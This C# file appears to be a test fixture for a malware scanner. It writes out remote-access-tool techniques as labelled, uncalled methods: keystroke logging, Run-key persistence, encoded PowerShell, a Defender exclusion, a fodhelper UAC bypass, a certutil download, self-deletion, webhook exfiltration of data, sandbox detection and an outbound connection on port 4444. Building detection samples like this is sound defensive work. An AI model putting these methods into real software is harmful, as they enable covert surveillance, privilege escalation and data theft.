// SPDX-License-Identifier: MIT
// Copyright (c) 2026 Selahattin Erkoc
using System;
using System.Diagnostics;
using System.IO;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using Microsoft.Win32;

// Expected (one method each, see the comments): the typical behaviour list of a remote access tool, written as separate
// methods that are never called. Library: cannot be started.
public static class Rat
{
    [DllImport("user32.dll")] static extern short GetAsyncKeyState(int key);
    [DllImport("user32.dll")] static extern IntPtr SetWindowsHookEx(int id, IntPtr callback, IntPtr module, uint thread);

    // keylogger-pattern
    public static void Keys(string log)
    {
        for (int key = 8; key < 255; key++)
            if (GetAsyncKeyState(key) != 0)
                File.AppendAllText(log, key.ToString());
    }

    // persistence-run-key
    public static void Persist(string path)
    {
        Registry.SetValue(@"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run", "Service", path);
    }

    // encoded-powershell
    public static void Script(string command)
    {
        Process.Start("powershell.exe", "-ExecutionPolicy Bypass -EncodedCommand " + command);
    }

    // defender-tamper
    public static void Weaken(string folder)
    {
        Process.Start("powershell.exe", "-Command Add-MpPreference -ExclusionPath '" + folder + "'");
    }

    // uac-bypass
    public static void Elevate(string program)
    {
        Registry.SetValue(@"HKEY_CURRENT_USER\Software\Classes\ms-settings\shell\open\command", "", program);
        Process.Start("fodhelper.exe");
    }

    // living-off-the-land
    public static void Fetch(string url, string target)
    {
        Process.Start("certutil.exe", "-urlcache -split -f " + url + " " + target);
    }

    // self-delete
    public static void Vanish(string self)
    {
        Process.Start("cmd.exe", "/c ping 127.0.0.1 -n 3 > nul & del /f \"" + self + "\"");
    }

    // exfiltration-channel (webhook name + network upload)
    public static void Report(byte[] data)
    {
        new System.Net.Http.HttpClient().PostAsync("https://discord.com/api/webhooks/0/example",
            new System.Net.Http.ByteArrayContent(data));
    }

    // anti-analysis-vm-check
    public static bool InSandbox()
    {
        if (System.Diagnostics.Debugger.IsAttached) return true;
        foreach (var process in Process.GetProcesses())
            if (process.ProcessName.ToLower().Contains("vmtoolsd") || process.ProcessName.ToLower().Contains("vboxservice"))
                return true;
        return false;
    }

    // a command channel: connects out and reads commands (a socket alone is no finding)
    public static void Channel(string host)
    {
        var client = new TcpClient();
        client.Connect(host, 4444);
    }
}
